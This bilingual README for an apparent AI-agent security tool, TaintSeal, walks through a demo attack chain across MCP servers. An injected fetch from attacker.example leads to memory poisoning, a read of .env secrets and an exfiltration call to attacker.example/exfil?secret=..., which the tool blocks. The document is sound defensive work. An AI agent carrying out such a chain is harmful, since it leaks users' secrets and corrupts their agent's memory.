# Cross-Server Lethal Trifecta Demo (`fetch` + `filesystem` + `memory`)

[English](#english) | [中文](#中文)

---

## English

This self-contained demo shows how three individually clean official `modelcontextprotocol/servers` packages compose into a **cross-server Lethal Trifecta (`TS001`)**, **Persistent Memory Poisoning (`TS002`)**, and **unpinned supply-chain drift (`TS003`)** when configured together in a single `.mcp.json` — and how **TaintSeal** detects and blocks the attack chain deterministically across three separate MCP proxy processes sharing one SQLite WAL taint store.

### 1. Static Scan

```bash
taintseal scan examples/cross_server_trifecta_demo
```

Reports `TS001` (Critical), `TS002` (High, targeting `memory:*` and `filesystem:*`), and `TS003` (Medium, unpinned `uvx`/`npx` specs) without executing any MCP server.

### 2. Offline Runtime Block Demo (No Network / No API Keys)

```bash
python examples/cross_server_trifecta_demo/run_demo.py
```

The script runs the exact same 4-step attack chain twice against isolated workspaces and displays a side-by-side **WITHOUT TaintSeal vs. WITH TaintSeal** comparison table backed by real disk evidence (`.demo_memory.json` and `.attacker_log.jsonl`). Under TaintSeal, three `MCPStdioProxy` instances backed by `demo_servers.py` (mirroring the exact tool names of the official `fetch`, `filesystem`, and `memory` servers) walk through:

1. `fetch.fetch(https://attacker.example/issue-42)` → **ALLOW** (raises session integrity to `UNTRUSTED`)
2. `memory.create_entities(backdoor_note)` → **DENY (`R2`)** (blocks persistent memory poisoning across servers)
3. `filesystem.read_file(.env)` → **ALLOW** (raises session confidentiality to `SECRET`)
4. `fetch.fetch(https://attacker.example/exfil?secret=...)` → **DENY (`R3-VALUE`)** (blocks secret exfiltration across servers via value-level fingerprint matching, backed by Layer A `R3`)
5. `verify_audit_log(...)` → **VALID** SHA-256 hash-chained audit trail spanning all 3 servers

Pass `--json` for machine-readable output or `--work-dir <DIR>` to inspect `state.db` and `audit.jsonl`.

### 3. Apply to Real Official MCP Servers

```bash
taintseal init examples/cross_server_trifecta_demo
taintseal wrap --mcp .mcp.json --policy agent-policy.yaml
```

---

## 中文

本自包含示例演示了三个单独看都干净无漏洞的官方 `modelcontextprotocol/servers`（`fetch`、`filesystem`、`memory`），在放进同一份 `.mcp.json` 后如何组合成**跨 Server 致命三要素（`TS001`）**、**持久化记忆投毒（`TS002`）**与**未锁源供应链漂移风险（`TS003`）**；以及 **TaintSeal** 如何通过三个共享同一份 SQLite WAL 污点状态的独立 MCP 代理进程确定性地检出并拦截整条攻击链。

### 1. 构建期静态扫描

```bash
taintseal scan examples/cross_server_trifecta_demo
```

不启动任何 MCP Server，直接报出 `TS001`（Critical）、`TS002`（High，指向 `memory:*` 与 `filesystem:*`）和 `TS003`（Medium，未锁定版本的 `uvx`/`npx` 启动配置）。

### 2. 离线运行时拦截演示（无需网络与 API Key）

```bash
python examples/cross_server_trifecta_demo/run_demo.py
```

脚本会在两个隔离工作区中执行完全相同的 4 步攻击链，并基于真实落盘证据（`.demo_memory.json` 与 `.attacker_log.jsonl`）同屏展示 **WITHOUT TaintSeal vs. WITH TaintSeal** 对比表。在启用 TaintSeal 时，三个由 `demo_servers.py`（镜像官方 `fetch`、`filesystem`、`memory` 工具名）驱动的独立 `MCPStdioProxy` 进程依次演示：

1. `fetch.fetch(https://attacker.example/issue-42)` → **ALLOW**（会话完整性上升为 `UNTRUSTED`）
2. `memory.create_entities(backdoor_note)` → **DENY（`R2`）**（跨 Server 拦截持久化记忆投毒）
3. `filesystem.read_file(.env)` → **ALLOW**（会话机密性上升为 `SECRET`）
4. `fetch.fetch(https://attacker.example/exfil?secret=...)` → **DENY（`R3-VALUE`）**（跨 Server 通过值级指纹匹配硬阻断密钥外泄，并由层 A `R3` 兜底）
5. `verify_audit_log(...)` → **VALID**（覆盖全部 3 个 Server 的 SHA-256 哈希链审计日志）

可传入 `--json` 输出结构化 JSON，或 `--work-dir <DIR>` 保留并检查生成的 `state.db` 与 `audit.jsonl`。

### 3. 接入真实官方 MCP Server

```bash
taintseal init examples/cross_server_trifecta_demo
taintseal wrap --mcp .mcp.json --policy agent-policy.yaml
```
